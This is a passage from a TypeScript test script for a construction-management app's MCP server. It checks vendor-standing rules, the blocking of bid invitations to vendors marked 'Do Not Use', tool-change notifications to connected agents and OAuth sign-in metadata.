  check(isDoNotUseVendor(dnu) && !isPreferredVendor(dnu) && dnu.vendorStanding === 'Do Not Use', 'buildAccount sets vendorStanding: Do Not Use');
  check(!isPreferredVendor(std) && !isDoNotUseVendor(std) && std.vendorStanding === undefined, 'buildAccount omits vendorStanding for standard accounts');
  const preserved = buildAccount(st.db, { name: pref.name, types: pref.types, phone: '555-1234' }, pref);
  check(preserved.vendorStanding === 'Preferred', 'unrelated edits preserve existing vendorStanding');
  const cleared = buildAccount(st.db, { name: dnu.name, types: dnu.types, vendorStanding: '' }, dnu);
  check(cleared.vendorStanding === undefined && !isDoNotUseVendor(cleared), 'empty string clears vendorStanding back to standard');
  const ordered = [std, dnu, pref].sort(compareVendorsByStanding);
  check(ordered[0].id === pref.id && ordered[1].id === std.id && ordered[2].id === dnu.id, 'compareVendorsByStanding ranks Preferred first, Standard middle, Do Not Use last');

  // MCP create_account & update_account with vendorStanding + list_records filter
  const created = await call(c, 'create_account', {
    name: 'Beacon Electric Test',
    types: ['Vendor', 'Subcontractor'],
    trade: 'Electrical',
    vendorStanding: 'Preferred',
  });
  const newId = created.data?.id as string;
  check(!created.error && newId && st.db.accounts.find((a) => a.id === newId)?.vendorStanding === 'Preferred', 'create_account sets vendorStanding: Preferred');

  const listedPref = await call(c, 'list_records', { collection: 'accounts', where: { vendorStanding: 'Preferred' } });
  check(listedPref.data?.records?.some((r: { id: string }) => r.id === newId), 'list_records filters accounts by vendorStanding: Preferred');

  const markedDnu = await call(c, 'update_account', { id: newId, vendorStanding: 'Do Not Use' });
  check(!markedDnu.error && st.db.accounts.find((a) => a.id === newId)?.vendorStanding === 'Do Not Use', 'update_account changes vendorStanding to Do Not Use');
  check(
    fake.history.some((h) => h.record_id === newId && h.description.includes('Marked Beacon Electric Test as Do Not Use')),
    'vendorStanding change writes a clear history description',
  );

  // Bidding refuses Do Not Use vendors (pure helper & MCP invite_vendors)
  const openPkg = (st.db as unknown as BidsDb).bidPackages.find((p) => p.status === 'Draft' || p.status === 'Out for bid')!;
  const whyBlocked = whyNotInvite(st.db as unknown as BidsDb, openPkg.id, [newId]);
  check(whyBlocked.includes('Do Not Use') && whyBlocked.includes('Beacon Electric Test'), `whyNotInvite refuses Do Not Use vendors ("${whyBlocked}")`);
  const bidsBefore = (st.db as unknown as BidsDb).bids.length;
  const blockedInvite = await call(c, 'invite_vendors', { packageId: openPkg.id, vendorIds: [newId] });
  check(blockedInvite.error.includes('Do Not Use') && (st.db as unknown as BidsDb).bids.length === bidsBefore, 'MCP invite_vendors refuses Do Not Use vendors and creates no bids');

  // Clearing vendorStanding allows inviting again, and bid_comparison surfaces vendorStanding
  const restored = await call(c, 'update_account', { id: newId, vendorStanding: '' });
  check(!restored.error && st.db.accounts.find((a) => a.id === newId)?.vendorStanding === undefined, 'update_account clears vendorStanding with empty string');
  const promoted = await call(c, 'update_account', { id: newId, vendorStanding: 'Preferred' });
  check(!promoted.error && st.db.accounts.find((a) => a.id === newId)?.vendorStanding === 'Preferred', 'update_account sets vendorStanding back to Preferred');
  const allowedInvite = await call(c, 'invite_vendors', { packageId: openPkg.id, vendorIds: [newId] });
  check(!allowedInvite.error && (st.db as unknown as BidsDb).bids.length === bidsBefore + 1, 'MCP invite_vendors succeeds once vendor is Preferred');
  const cmp = await call(c, 'bid_comparison', { packageId: openPkg.id });
  check(
    cmp.data?.bids?.some((b: { vendor?: string; vendorStanding?: string }) => b.vendor === 'Beacon Electric Test' && b.vendorStanding === 'Preferred'),
    'bid_comparison includes vendorStanding on invited bids',
  );
}

// ── The current protocol (2026-07-28) as well as the older one used above ─────────────────
{
  const st: Store = { db: { ...store.db, plugins: undefined } };
  const m = await connect(st, { modern: true });
  check((await m.listTools()).tools.length === (await (await connect(st)).listTools()).tools.length, 'modern and older clients get the same tools');
  check((await call(m, 'company_overview')).data?.company === st.db.companyName, 'tools work on the modern protocol');
}

// ── Telling connected agents about changes ─────────────────────────────────────────────────
{
  check(eventsFor({ collection: '$meta', id: 'plugins' }).some((e) => e.kind === 'tools_list_changed'), 'a plugin change means new tools');
  check(eventsFor({ collection: 'jobs', id: 'j1' }).length === 0, 'other records change nothing for agents');
  const st: Store = { db: { ...store.db, plugins: undefined } };
  const bus = new InMemoryServerEventBus();
  let seen: string[] | null = null;
  const listening = await connect(st, { modern: true, bus, onToolsChanged: (n) => (seen = n) });
  await new Promise((r) => setTimeout(r, 200));
  st.db = { ...st.db, plugins: { off: ['buildtrack.procurement'], roles: {} } };
  bus.publish({ kind: 'tools_list_changed' });
  for (let i = 0; i < 40 && !seen; i++) await new Promise((r) => setTimeout(r, 50));
  check(seen !== null && !(seen as string[]).includes('list_selections') && (seen as string[]).includes('bills_owed'), 'a listening agent is told, and gets the new tool list');
  await listening.close();
}

const meta = protectedResourceMetadata(new Request('https://app.example.com/mcp'), { supabaseUrl: 'https://x.supabase.co', supabaseKey: 'k' });
check(meta.resource === 'https://app.example.com/mcp' && meta.authorization_servers[0] === 'https://x.supabase.co/auth/v1', 'sign-in metadata points at the Supabase OAuth server');

console.log(failures ? `\n${failures} failed` : '\nAll passed');
process.exit(failures ? 1 : 0);
